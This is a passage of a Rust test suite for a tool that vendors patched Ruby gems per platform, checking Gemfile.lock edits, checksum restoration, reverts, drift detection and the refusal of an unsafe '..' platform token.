        /// (`*.gemspec text`) converts a file of the tree, so the
        /// `.gitattributes` is emptied.
        #[tokio::test]
        async fn a_prebuilds_gitattributes_over_the_stub_gemspec_is_emptied() {
            let shipping = |platform: &'static str| Served {
                gem: Some(make_gem(&[
                    (RB, RB_PATCHED),
                    (SO, platform.as_bytes()),
                    (".gitattributes", &b"*.gemspec text\n"[..]),
                ])),
                ..served(platform)
            };
            let (_tmp, root, record) = project(&lock(None)).await;
            let (_server, cfg) = service(UUID, &[shipping(DARWIN), shipping(LINUX)]).await;
            let (result, _, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert!(
                ts::has_warning(&warnings, "vendor_gem_gitattributes_neutralized"),
                "{warnings:?}"
            );
            for platform in [DARWIN, LINUX] {
                let tree = root.join(rel(UUID)).join(platform);
                assert!(tree.join("nokogiri.gemspec").is_file(), "{platform}");
                assert_eq!(std::fs::read(tree.join(".gitattributes")).unwrap(), b"");
            }
        }

        /// A `.gitattributes` a platform's own patch rewrites is that
        /// patch's, kept as it has it, whether or not the patch the gem is
        /// vendored through lists the file: an in-sync run does not call
        /// it one an earlier release left behind.
        #[tokio::test]
        async fn a_gitattributes_a_platform_patch_rewrites_is_not_reported() {
            const ATTRS: &str = ".gitattributes";
            const PATCHED_RULES: &[u8] = b"*.rb text\n";
            let shipping = |platform: &'static str| Served {
                gem: Some(make_gem(&[
                    (RB, RB_PATCHED),
                    (SO, platform.as_bytes()),
                    (ATTRS, PATCHED_RULES),
                ])),
                ..served(platform)
            };
            let (_tmp, root, record) = project(&lock(None)).await;
            let (_server, cfg) = service(UUID, &[shipping(DARWIN), shipping(LINUX)]).await;
            let mut records = build_records(&record);
            for (_, build) in &mut records {
                build.files.insert(
                    ATTRS.to_string(),
                    PatchFileInfo {
                        before_hash: compute_git_sha256_from_bytes(b"*.c text\n"),
                        after_hash: compute_git_sha256_from_bytes(PATCHED_RULES),
                        mode: None,
                    },
                );
            }
            let builds: Vec<GemBuildPatch<'_>> = records
                .iter()
                .map(|(platform, record)| GemBuildPatch { platform, record })
                .collect();
            let installed = not_installed(&root);
            let (result, entry, warnings) =
                unwrap_done(vendor_with(&root, &installed, &record, &builds, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert!(
                !ts::has_warning(&warnings, "vendor_gem_gitattributes_neutralized"),
                "{warnings:?}"
            );
            ts::persist(&root, NOKO, entry.expect("a ledger entry")).await;
            let (again, rerun_entry, warnings) =
                unwrap_done(vendor_with(&root, &installed, &record, &builds, &cfg, false).await);
            assert!(again.success && rerun_entry.is_none(), "{:?}", again.error);
            assert_eq!(warnings, [], "the patch's own file is not a leftover");
            for platform in [DARWIN, LINUX] {
                let file = root.join(rel(UUID)).join(platform).join(ATTRS);
                assert_eq!(std::fs::read(file).unwrap(), PATCHED_RULES, "{platform}");
            }
        }

        /// A platform names a directory under the vendored dir, and the lock
        /// it is read from is committed data: one that is no plain directory
        /// name is refused before anything is asked or written.
        #[tokio::test]
        async fn an_unsafe_platform_token_is_refused() {
            let poisoned = lock(None).replace("1.18.10-x86_64-linux-gnu", "1.18.10-..");
            let (_tmp, root, record) = project(&poisoned).await;
            let before = ts::tree_snapshot(&root);
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let (code, detail) =
                unwrap_refused(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert_eq!(code, "unsafe_coordinates");
            assert!(detail.contains("`..`"), "{detail}");
            assert_eq!(ts::tree_snapshot(&root), before);
            assert_eq!(ts::request_count(&server).await, 0);
        }

        /// Without the ruby gem's patch (it is not offered to the run) the
        /// gem is vendored all the same, through the patch of one locked
        /// platform: that patch names the directory and the ledger entry,
        /// every tree is still its own platform's, and all of them must
        /// name the same fix. A re-run finds the copy in sync and asks
        /// nothing. A platform's patch by itself is never vendored.
        #[tokio::test]
        async fn a_fix_without_its_source_patch_is_vendored_through_a_platforms_patch() {
            const LEAD: &str = "pkg:gem/nokogiri@1.18.10?platform=arm64-darwin";
            let (_tmp, root, record) = project(&lock(None)).await;
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let records = build_records(&record);
            let builds: Vec<GemBuildPatch<'_>> = records
                .iter()
                .map(|(platform, record)| GemBuildPatch { platform, record })
                .collect();
            let lead = &records[0].1;
            assert_eq!(records[0].0, DARWIN);
            let installed = not_installed(&root);

            // By itself: refused, with nothing asked.
            let (code, _) =
                unwrap_refused(vendor_as(LEAD, &root, &installed, lead, &[], &cfg, false).await);
            assert_eq!(code, "platform_gem_unsupported");
            assert_eq!(ts::request_count(&server).await, 0);

            let (result, entry, _) =
                unwrap_done(vendor_as(LEAD, &root, &installed, lead, &builds, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            let entry = entry.expect("a ledger entry");
            assert_eq!(entry.uuid, lead.uuid, "named after the leading patch");
            assert_eq!(entry.artifact.path, rel(&lead.uuid));
            assert_eq!(entry.gem_tree_platforms(), [DARWIN, LINUX]);
            let built: Vec<&str> = entry.gem_builds.iter().map(|b| b.uuid.as_str()).collect();
            assert_eq!(
                built,
                [records[0].1.uuid.as_str(), records[1].1.uuid.as_str()]
            );
            assert_eq!(
                text(root.join(GEMFILE_LOCK)).await,
                vendored(&rel(&lead.uuid), None)
            );
            for platform in [DARWIN, LINUX] {
                assert_eq!(
                    tokio::fs::read(root.join(rel(&lead.uuid)).join(platform).join(SO))
                        .await
                        .unwrap(),
                    platform.as_bytes()
                );
            }

            // In sync on the next run: nothing is asked or written.
            ts::persist(&root, LEAD, entry).await;
            let asked = ts::request_count(&server).await;
            let before = ts::tree_snapshot(&root);
            let again = vendor_as(LEAD, &root, &installed, lead, &builds, &cfg, false).await;
            let (result, _, _) = unwrap_done(again);
            assert!(result.success, "{:?}", result.error);
            assert_eq!(ts::request_count(&server).await, asked);
            assert_eq!(ts::tree_snapshot(&root), before);
        }

        /// A leading platform patch whose own gem is still being built is
        /// that platform's wait alone: the other platforms, whose patches
        /// are ready and of one fix, are not called patches of another fix.
        #[tokio::test]
        async fn a_leading_platform_patch_that_is_not_ready_is_named_alone() {
            const LEAD: &str = "pkg:gem/nokogiri@1.18.10?platform=arm64-darwin";
            let (_tmp, root, record) = project(&lock(None)).await;
            let pending = Served {
                gem: None,
                ..served(DARWIN)
            };
            let (_server, cfg) = service(UUID, &[pending, served(LINUX)]).await;
            let records = build_records(&record);
            let builds: Vec<GemBuildPatch<'_>> = records
                .iter()
                .map(|(platform, record)| GemBuildPatch { platform, record })
                .collect();
            let before = ts::tree_snapshot(&root);
            let outcome = vendor_as(
                LEAD,
                &root,
                &not_installed(&root),
                &records[0].1,
                &builds,
                &cfg,
                false,
            )
            .await;
            let (code, detail) = unwrap_refused(outcome);
            assert_eq!(code, "vendor_prebuilt_platform_pending", "{detail}");
            assert!(
                detail.contains(
                    "(`arm64-darwin`: its patched gem is still being built; `x86_64-linux-gnu` \
                     has one)"
                ),
                "{detail}"
            );
            assert!(!detail.contains("another fix"), "{detail}");
            assert_eq!(ts::tree_snapshot(&root), before);
        }

        /// A platform's patch that leads its fix still holds every other
        /// platform to that fix: a tree of another fix is never mixed in.
        #[tokio::test]
        async fn a_leading_platform_patch_refuses_a_tree_of_another_fix() {
            const LEAD: &str = "pkg:gem/nokogiri@1.18.10?platform=arm64-darwin";
            let (_tmp, root, record) = project(&lock(None)).await;
            let other = Served {
                built_from: Some(UUID_B),
                ..served(LINUX)
            };
            let (_server, cfg) = service(UUID, &[served(DARWIN), other]).await;
            let records = build_records(&record);
            let builds: Vec<GemBuildPatch<'_>> = records
                .iter()
                .map(|(platform, record)| GemBuildPatch { platform, record })
                .collect();
            let before = ts::tree_snapshot(&root);
            let outcome = vendor_as(
                LEAD,
                &root,
                &not_installed(&root),
                &records[0].1,
                &builds,
                &cfg,
                false,
            )
            .await;
            let (code, detail) = unwrap_refused(outcome);
            assert_eq!(code, "vendor_prebuilt_platform_pending", "{detail}");
            assert!(
                detail.contains(&format!(
                    "`x86_64-linux-gnu`: its patch {} belongs to another fix (it was built from \
                     {UUID_B})",
                    records[1].1.uuid
                )),
                "{detail}"
            );
            assert_eq!(ts::tree_snapshot(&root), before);
        }

        /// [`served`] for a patch that stands alone: its reference names
        /// no patch it was built from (`rebuiltFromUuid: null`).
        fn served_alone(platform: &'static str) -> Served {
            Served {
                built_from: Some(""),
                ..served(platform)
            }
        }

        /// A platform's patch that stands alone is its own fix: the fix has
        /// no patch of the ruby gem (a change in the code only that
        /// platform's gem holds, as a `java` gem's jar). A lock that names
        /// that one platform is vendored through it.
        #[tokio::test]
        async fn a_platform_patch_that_stands_alone_is_vendored_for_its_one_platform() {
            const LEAD: &str = "pkg:gem/nokogiri@1.18.10?platform=arm64-darwin";
            let darwin_only = |text: String| {
                text.replace(
                    "    nokogiri (1.18.10-x86_64-linux-gnu)\n      racc (~> 1.4)\n",
                    "",
                )
                .replace("  arm64-darwin\n  x86_64-linux-gnu\n", "  arm64-darwin\n")
            };
            let (_tmp, root, record) = project(&darwin_only(lock(None))).await;
            let (_server, cfg) = service(UUID, &[served_alone(DARWIN)]).await;
            let records = build_records(&record);
            let lead = &records[0].1;
            assert_eq!(records[0].0, DARWIN);
            let builds = [GemBuildPatch {
                platform: DARWIN,
                record: lead,
            }];
            let outcome = vendor_as(
                LEAD,
                &root,
                &not_installed(&root),
                lead,
                &builds,
                &cfg,
                false,
            )
            .await;
            let (result, entry, _) = unwrap_done(outcome);
            assert!(result.success, "{:?}", result.error);
            let entry = entry.expect("a ledger entry");
            assert_eq!(entry.uuid, lead.uuid, "named after the platform's patch");
            assert_eq!(entry.gem_tree_platforms(), [DARWIN]);
            assert_eq!(
                text(root.join(GEMFILE_LOCK)).await,
                darwin_only(vendored(&rel(&lead.uuid), None))
            );
        }

        /// Two platforms' patches that each stand alone are two fixes:
        /// nothing says they are of one, so their trees are never mixed.
        #[tokio::test]
        async fn platform_patches_that_each_stand_alone_are_not_one_fix() {
            const LEAD: &str = "pkg:gem/nokogiri@1.18.10?platform=arm64-darwin";
            let (_tmp, root, record) = project(&lock(None)).await;
            let (_server, cfg) = service(UUID, &[served_alone(DARWIN), served_alone(LINUX)]).await;
            let records = build_records(&record);
            let builds: Vec<GemBuildPatch<'_>> = records
                .iter()
                .map(|(platform, record)| GemBuildPatch { platform, record })
                .collect();
            let before = ts::tree_snapshot(&root);
            let outcome = vendor_as(
                LEAD,
                &root,
                &not_installed(&root),
                &records[0].1,
                &builds,
                &cfg,
                false,
            )
            .await;
            let (code, detail) = unwrap_refused(outcome);
            assert_eq!(code, "vendor_prebuilt_platform_pending", "{detail}");
            assert!(
                detail.contains(&format!(
                    "(`x86_64-linux-gnu`: its patch {} was not built from this fix's patch; \
                     `arm64-darwin` has one)",
                    records[1].1.uuid
                )),
                "{detail}"
            );
            assert_eq!(ts::tree_snapshot(&root), before);
        }

        /// A platform's patch that stands alone is no build of the ruby
        /// gem's patch either: a fix led by that patch waits for it.
        #[tokio::test]
        async fn a_platform_patch_that_stands_alone_is_no_build_of_the_source_patch() {
            let (_tmp, root, record) = project(&lock(None)).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served_alone(LINUX)]).await;
            let before = ts::tree_snapshot(&root);
            let (code, detail) =
                unwrap_refused(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert_eq!(code, "vendor_prebuilt_platform_pending", "{detail}");
            assert!(
                detail.contains(&format!(
                    "(`x86_64-linux-gnu`: its patch {} was not built from this fix's patch; \
                     `arm64-darwin` has one)",
                    build_uuid(UUID, LINUX)
                )),
                "{detail}"
            );
            assert_eq!(ts::tree_snapshot(&root), before);
        }

        /// The vendored dir is named after the fix's source patch, so it
        /// stays where it is when the lock gains a platform: the manifest
        /// and the lock's `PATH` section are unchanged, the copy gains that
        /// platform's tree from that platform's own patch, and the ledger
        /// its record.
        #[tokio::test]
        async fn a_lock_that_gains_a_platform_keeps_its_vendored_dir() {
            let darwin_only = |text: String| {
                text.replace(
                    "    nokogiri (1.18.10-x86_64-linux-gnu)\n      racc (~> 1.4)\n",
                    "",
                )
                .replace("  arm64-darwin\n  x86_64-linux-gnu\n", "  arm64-darwin\n")
            };
            let (_tmp, root, record) = project(&darwin_only(lock(None))).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            // Both platforms' patches are at hand; the lock names one.
            let first = vendor_and_persist(&root, &record, &cfg).await;
            assert_eq!(first.gem_tree_platforms(), [DARWIN]);
            assert!(!root.join(rel(UUID)).join(LINUX).exists());
            let gemfile = text(root.join(GEMFILE)).await;
            assert_eq!(
                text(root.join(GEMFILE_LOCK)).await,
                darwin_only(vendored(&rel(UUID), None))
            );

            // The lock gains the linux entry under the vendored section.
            tokio::fs::write(root.join(GEMFILE_LOCK), vendored(&rel(UUID), None))
                .await
                .unwrap();
            let (result, entry, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert!(
                warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
                "{warnings:?}"
            );
            let entry = entry.expect("a refreshed entry");
            assert_eq!(entry.gem_tree_platforms(), [DARWIN, LINUX]);
            assert_eq!(entry.artifact.path, rel(UUID), "the same directory");
            assert_eq!(
                text(root.join(GEMFILE)).await,
                gemfile,
                "the same manifest line"
            );
            assert_eq!(
                text(root.join(GEMFILE_LOCK)).await,
                vendored(&rel(UUID), None),
                "the lock is not edited again"
            );
            assert_eq!(
                tokio::fs::read(root.join(rel(UUID)).join(LINUX).join(SO))
                    .await
                    .unwrap(),
                LINUX.as_bytes()
            );
        }

        /// A project an earlier development build vendored: its ledger
        /// entry names the platforms and no patch of their own
        /// (`gemPlatforms`), and every tree came with the ruby gem's patch.
        /// Reading it does not fail, the copy still verifies against that
        /// one patch, and revert restores the project byte for byte. A run
        /// that has a patch for every locked platform rebuilds the copy from
        /// those patches in the same directory and records them; a run that
        /// has none leaves the copy in force and says so, with no request.
        #[tokio::test]
        async fn a_copy_an_earlier_build_vendored_is_kept_converted_and_reverted() {
            let original = lock(Some(&checksums(&sha('a'), &sha('b'))));
            let (_tmp, root, record) = project(&original).await;
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let entry = vendor_and_persist(&root, &record, &cfg).await;

            // The entry as the earlier build wrote it.
            let mut value = serde_json::to_value(&entry).unwrap();
            let object = value.as_object_mut().unwrap();
            assert!(object.remove("gemBuilds").is_some());
            object.insert(
                "gemPlatforms".to_string(),
                serde_json::json!([DARWIN, LINUX]),
            );
            let legacy: VendorEntry =
                serde_json::from_value(value).expect("the earlier shape still reads");
            assert!(legacy.gem_builds.is_empty());
            assert_eq!(legacy.gem_tree_platforms(), [DARWIN, LINUX]);
            ts::persist(&root, NOKO, legacy.clone()).await;
            assert!(text(root.join(".socket/vendor/state.json"))
                .await
                .contains("\"gemPlatforms\""));
            assert_eq!(
                check_vendored_artifact(&root, &legacy, &record).await,
                ArtifactHealth::Healthy
            );
            // A restore from the ledger alone has no patch to ask for.
            let why = recorded_builds(&legacy).unwrap_err();
            assert!(
                why.contains("run `socket-patch scan --mode vendored` to vendor it again"),
                "{why}"
            );

            // No platform patch at hand: the copy stays, and the run says so.
            let snapshot = ts::tree_snapshot(&root);
            let requests = ts::request_count(&server).await;
            for dry_run in [true, false] {
                let (kept, refreshed, warnings) = unwrap_done(
                    vendor_with(&root, &not_installed(&root), &record, &[], &cfg, dry_run).await,
                );
                assert!(kept.success, "{:?}", kept.error);
                assert!(refreshed.is_none(), "the ledger entry is left as it is");
                let said: Vec<&str> = warnings.iter().map(|w| w.code).collect();
                assert_eq!(said, [BUILDS_KEPT], "{warnings:?}");
                assert!(
                    warnings[0].detail.contains(
                        "no patch of this fix is available for `arm64-darwin`, \
                         `x86_64-linux-gnu` now"
                    ),
                    "{}",
                    warnings[0].detail
                );
                assert_eq!(ts::tree_snapshot(&root), snapshot, "dry_run={dry_run}");
            }
            assert_eq!(
                ts::request_count(&server).await,
                requests,
                "nothing is asked"
            );

            // A patch for every locked platform: the copy is rebuilt from
            // them where it is, and the ledger gains their records.
            let pair = (
                text(root.join(GEMFILE)).await,
                text(root.join(GEMFILE_LOCK)).await,
            );
            let (result, converted, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert!(
                warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
                "{warnings:?}"
            );
            let converted = converted.expect("a refreshed entry");
            assert_eq!(converted.artifact.path, legacy.artifact.path);
            assert_eq!(converted.gem_builds.len(), 2);
            assert!(converted.gem_platforms.is_empty());
            assert_eq!(
                (
                    text(root.join(GEMFILE)).await,
                    text(root.join(GEMFILE_LOCK)).await
                ),
                pair,
                "the pair edit stands"
            );
            ts::persist(&root, NOKO, converted).await;
            let saved = crate::vendor::load_state(&root).await.unwrap().entries[NOKO].clone();
            assert_eq!(saved.gem_builds.len(), 2);
            assert!(
                !saved.wiring.is_empty(),
                "the first run's wiring records are carried forward"
            );

            // Revert from the earlier entry: both files byte for byte.
            ts::persist(&root, NOKO, legacy.clone()).await;
            let reverted = revert_gem(&legacy, &root, false).await;
            assert!(reverted.success, "{:?}", reverted.error);
            assert_eq!(text(root.join(GEMFILE)).await, GEMFILE_NOKO);
            assert_eq!(text(root.join(GEMFILE_LOCK)).await, original);
            assert!(!root.join(rel(UUID)).exists());
        }

        /// The lock edit on its own: the blocks move verbatim and in lock
        /// order (a direct and a transitive gem), revert splices them back,
        /// and shapes bundler never writes fail closed.
        #[test]
        fn the_lock_edit_moves_every_platform_block_and_fails_closed() {
            let registry = checksums(&sha('a'), &sha('b'));
            let transitive = lock(None).replace("  nokogiri (~> 1.18)\n", "");
            for before in [lock(None), lock(Some(&registry)), transitive] {
                let edit = edit_lock(&before, "nokogiri", "1.18.10", &rel(UUID)).unwrap();
                assert_eq!(edit.platforms, [DARWIN, LINUX]);
                assert_eq!(edit.removed_spec_block.join("\n") + "\n", BLOCKS);
                assert!(!edit.rewired_ours);
                let (original, new) = lock_record_lines(&edit);
                let reverted = revert_lock_text(&edit.text, &original, &new).unwrap();
                // The checksum record restores the registry tokens.
                let reverted = match reverted.split_once("CHECKSUMS\n") {
                    Some((head, entries)) => {
                        let entries = edit.checksum_rewrites.iter().fold(
                            entries.to_string(),
                            |text, (orig, bare)| {
                                text.replace(&format!("{bare}\n"), &format!("{orig}\n"))
                            },
                        );
                        format!("{head}CHECKSUMS\n{entries}")
                    }
                    None => reverted,
                };
                assert_eq!(reverted, before);

                // A patch update lifts the same blocks out of our section.
                let again = edit_lock(&edit.text, "nokogiri", "1.18.10", &rel(UUID_B)).unwrap();
                assert!(again.rewired_ours);
                assert_eq!(again.platforms, [DARWIN, LINUX]);
                assert_eq!(again.text, edit.text.replace(UUID, UUID_B));
            }

            let fails = |lock: String, why: &str| {
                let err = edit_lock(&lock, "nokogiri", "1.18.10", &rel(UUID))
                    .err()
                    .unwrap_or_else(|| panic!("must fail closed: {why}"));
                assert!(err.contains(why), "{err}");
            };
            // The platform entries apart from each other.
            fails(
                lock(None).replace(
                    "    nokogiri (1.18.10-x86_64-linux-gnu)\n      racc (~> 1.4)\n    puma (6.4.2)\n      nio4r (~> 2.0)\n",
                    "    puma (6.4.2)\n      nio4r (~> 2.0)\n    nokogiri (1.18.10-x86_64-linux-gnu)\n      racc (~> 1.4)\n",
                ),
                "apart from each other",
            );
            // One platform listed twice.
            fails(
                lock(None).replace(
                    "    puma (6.4.2)\n",
                    "    nokogiri (1.18.10-arm64-darwin)\n    puma (6.4.2)\n",
                ),
                "more than once",
            );
            // CHECKSUMS entries for builds the specs do not lock.
            fails(
                lock(Some(&registry)).replace(
                    "CHECKSUMS\n",
                    &format!("CHECKSUMS\n  nokogiri (1.18.10){}\n", sha('e')),
                ),
                "its specs do not lock",
            );
            fails(
                lock(Some(&registry)).replace(
                    "CHECKSUMS\n",
                    &format!(
                        "CHECKSUMS\n  nokogiri (1.18.10-aarch64-linux-musl){}\n",
                        sha('e')
                    ),
                ),
                "its specs do not lock",
            );
            // Our own section holding more than vendor wrote.
            let edit = edit_lock(&lock(None), "nokogiri", "1.18.10", &rel(UUID)).unwrap();
            fails(
                edit.text.replace(
                    "    nokogiri (1.18.10-arm64-darwin)\n",
                    "    nokogiri (1.18.10)\n    nokogiri (1.18.10-arm64-darwin)\n",
                ),
                "not the shape vendor wrote",
            );
        }

        /// The checksum record of a gem vendored as platform gems pairs each
        /// bare line with the registry line of the same entry: an entry that
        /// was bare before vendoring is left alone, a restored one has
        /// converged, and a missing one is drift that writes nothing.
        #[tokio::test]
        async fn the_checksum_record_restores_each_platform_line_or_none() {
            let lock_before = lock(Some(&checksums(&sha('a'), &sha('b'))));
            let (_tmp, root, record) = project(&lock_before).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let entry = vendor_and_persist(&root, &record, &cfg).await;
            let wired = text(root.join(GEMFILE_LOCK)).await;

            // One registry line already back (a partial hand restore).
            let partly = wired.replace(
                "  nokogiri (1.18.10-arm64-darwin)\n  nokogiri",
                &format!("  nokogiri (1.18.10-arm64-darwin){}\n  nokogiri", sha('a')),
            );
            assert_ne!(partly, wired);
            // One entry gone altogether: drift, and neither file is written.
            let drifted = wired.replace("  nokogiri (1.18.10-x86_64-linux-gnu)\n  puma", "  puma");
            assert_ne!(drifted, wired);
            let gemfile = text(root.join(GEMFILE)).await;
            tokio::fs::write(root.join(GEMFILE_LOCK), &drifted)
                .await
                .unwrap();
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(
                outcome
                    .warnings
                    .iter()
                    .any(|w| w.code == "vendor_lock_entry_drifted"),
                "{:?}",
                outcome.warnings
            );
            assert_eq!(text(root.join(GEMFILE_LOCK)).await, drifted);
            assert_eq!(text(root.join(GEMFILE)).await, gemfile);
            assert!(root.join(rel(UUID)).is_dir(), "the copy is kept on drift");

            tokio::fs::write(root.join(GEMFILE_LOCK), &partly)
                .await
                .unwrap();
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{:?}", outcome.error);
            assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
            assert_eq!(text(root.join(GEMFILE_LOCK)).await, lock_before);
            assert_eq!(text(root.join(GEMFILE)).await, GEMFILE_NOKO);
        }

        /// `lock` as `bundle lock --remove-platform x86_64-linux-gnu`
        /// leaves it: the platform, its spec block and its CHECKSUMS line
        /// are gone (bundler 4.0.18 on a registry lock and on a vendored
        /// one, #2283).
        fn without_linux(lock: &str) -> String {
            let block = "    nokogiri (1.18.10-x86_64-linux-gnu)\n      racc (~> 1.4)\n";
            assert!(lock.contains(block), "{lock}");
            let mut out = String::new();
            for line in lock.replace(block, "").split_inclusive('\n') {
                let checksum = line.starts_with("  nokogiri (1.18.10-x86_64-linux-gnu)");
                if line != "  x86_64-linux-gnu\n" && !checksum {
                    out.push_str(line);
                }
            }
            out
        }

        /// A platform bundler removed from the lock after the gem was
        /// vendored has nothing to restore: the revert puts back the
        /// entries of the platforms still locked, which is the lock bundler
        /// writes for the same removal on the registry lock (#2283).
        #[tokio::test]
        async fn a_platform_removed_from_the_lock_reverts_without_it() {
            for registry in [None, Some(checksums(&sha('a'), &sha('b')))] {
                let lock_before = lock(registry.as_deref());
                let (_tmp, root, record) = project(&lock_before).await;
                let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
                let entry = vendor_and_persist(&root, &record, &cfg).await;
                let removed = without_linux(&text(root.join(GEMFILE_LOCK)).await);
                tokio::fs::write(root.join(GEMFILE_LOCK), &removed)
                    .await
                    .unwrap();

                let outcome = revert_gem(&entry, &root, false).await;
                assert!(outcome.success, "{:?}", outcome.error);
                assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
                assert_eq!(
                    text(root.join(GEMFILE_LOCK)).await,
                    without_linux(&lock_before)
                );
                assert_eq!(text(root.join(GEMFILE)).await, GEMFILE_NOKO);
                assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
            }
        }

        /// The same removal on a pair that is already back on the registry
        /// (a hand restore, or a regenerated lock) has converged: nothing
        /// is written and the copy goes.
        #[tokio::test]
        async fn a_restored_lock_without_a_removed_platform_has_converged() {
            for registry in [None, Some(checksums(&sha('a'), &sha('b')))] {
                let lock_before = lock(registry.as_deref());
                let (_tmp, root, record) = project(&lock_before).await;
                let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
                let entry = vendor_and_persist(&root, &record, &cfg).await;
                let restored = without_linux(&lock_before);
                tokio::fs::write(root.join(GEMFILE_LOCK), &restored)
                    .await
                    .unwrap();
                tokio::fs::write(root.join(GEMFILE), GEMFILE_NOKO)
                    .await
                    .unwrap();

                let outcome = revert_gem(&entry, &root, false).await;
                assert!(outcome.success, "{:?}", outcome.error);
                assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
                assert_eq!(text(root.join(GEMFILE_LOCK)).await, restored);
                assert_eq!(text(root.join(GEMFILE)).await, GEMFILE_NOKO);
                assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
            }
        }

        /// Only the removal bundler makes counts as one. With the spec
        /// entry gone and the bare CHECKSUMS line vendor wrote still there,
        /// the platform is restored with the others. With a line vendor
        /// did not write in its place, another build of the gem in its
        /// place, no build of the gem left, or lines the entry grammar
        /// does not read, the record has drifted and neither file is
        /// written.
        #[tokio::test]
        async fn a_half_removed_platform_is_restored_or_drift() {
            let lock_before = lock(Some(&checksums(&sha('a'), &sha('b'))));
            let (_tmp, root, record) = project(&lock_before).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let entry = vendor_and_persist(&root, &record, &cfg).await;
            let wired = text(root.join(GEMFILE_LOCK)).await;
            let gemfile = text(root.join(GEMFILE)).await;
            let block = "    nokogiri (1.18.10-x86_64-linux-gnu)\n      racc (~> 1.4)\n";
            let spec_only = wired.replace(block, "");
            let other_line = spec_only.replace(
                "  nokogiri (1.18.10-x86_64-linux-gnu)\n",
                &format!("  nokogiri (1.18.10-x86_64-linux-gnu){}\n", sha('e')),
            );
            assert_ne!(other_line, spec_only);
            // The platform respelled (a re-lock, a hand edit): another
            // build of the gem stands in its place.
            let respelled = wired.replace("1.18.10-x86_64-linux-gnu)", "1.18.10-x86_64-linux)");
            // Every build gone, CHECKSUMS lines and all.
            let none_left = without_linux(&wired)
                .replace(
                    "    nokogiri (1.18.10-arm64-darwin)\n      racc (~> 1.4)\n",
                    "",
                )
                .replace("  nokogiri (1.18.10-arm64-darwin)\n", "");
            assert!(!none_left.contains("nokogiri (1.18.10-"), "{none_left}");
            // The platform's lines in a line ending of their own, which
            // the entry grammar does not read.
            let unparsed = wired.replace(
                "1.18.10-x86_64-linux-gnu)\n",
                "1.18.10-x86_64-linux-gnu)\r\n",
            );
            for drifted in [other_line, respelled, none_left, unparsed] {
                assert_ne!(drifted, wired);
                tokio::fs::write(root.join(GEMFILE_LOCK), &drifted)
                    .await
                    .unwrap();
                let outcome = revert_gem(&entry, &root, false).await;
                assert!(
                    outcome
                        .warnings
                        .iter()
                        .any(|w| w.code == "vendor_lock_entry_drifted"),
                    "{drifted}: {:?}",
                    outcome.warnings
                );
                assert_eq!(text(root.join(GEMFILE_LOCK)).await, drifted);
                assert_eq!(text(root.join(GEMFILE)).await, gemfile);
                assert!(root.join(rel(UUID)).is_dir(), "the copy is kept on drift");
            }

            assert_ne!(spec_only, wired);
            tokio::fs::write(root.join(GEMFILE_LOCK), &spec_only)
                .await
                .unwrap();
            tokio::fs::write(root.join(GEMFILE), &gemfile)
                .await
                .unwrap();
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{:?}", outcome.error);
            assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
            assert_eq!(text(root.join(GEMFILE_LOCK)).await, lock_before);
            assert_eq!(text(root.join(GEMFILE)).await, GEMFILE_NOKO);
        }
    }

    /// #2582: a `gem "<name>"` line inside a `=begin` block, a heredoc body
    /// or the `__END__` section is text. Every reader of the Gemfile (the
    /// planner, the edit, the revert) reads declarations from code alone.
    mod gem_lines_that_are_not_code {
        use super::*;

        const RACK: &str = "gem \"rack\", \"~> 3.1\"";

        /// Gemfile bodies that hold [`RACK`] as text, by what holds it.
        fn text_twins() -> [(&'static str, String); 5] {
            [
                ("=begin block", format!("=begin\n{RACK}\n=end\n")),
                ("heredoc", format!("NOTE = <<TEXT\n{RACK}\nTEXT\n")),
                (
                    "squiggly heredoc",
                    format!("NOTE = <<~TEXT\n  {RACK}\nTEXT\n"),
                ),
                (
                    "two heredocs on a line",
                    format!("NOTES = [<<A, <<B]\nfirst\nA\n{RACK}\nB\n"),
                ),
                ("data section", format!("__END__\n{RACK}\n")),
            ]
        }

        /// A Gemfile whose only `gem "rack"` line is text does not declare
        /// rack: the plan is the managed block, in the file's line endings.
        #[test]
        fn a_gem_line_in_text_is_not_the_declaration() {
            for (what, twin) in text_twins() {
                for nl in ["\n", "\r\n"] {
                    let text = format!("source \"https://rubygems.org\"\n\ngem \"puma\"\n{twin}")
                        .replace('\n', nl);
                    match plan_gemfile_edit(&text, "rack", "3.2.6", "p") {
                        // A block appended behind `__END__` would be text
                        // too: refused, see the test below.
                        Err(why) if what == "data section" => {
                            assert!(why.contains("`__END__` data section"), "{nl:?}: {why}");
                        }
                        Ok(GemfilePlan::Append { block }) => {
                            assert!(block.ends_with(nl), "{what} {nl:?}: {block:?}");
                            let wired = apply_gemfile_plan(
                                &text,
                                &GemfilePlan::Append {
                                    block: block.clone(),
                                },
                            );
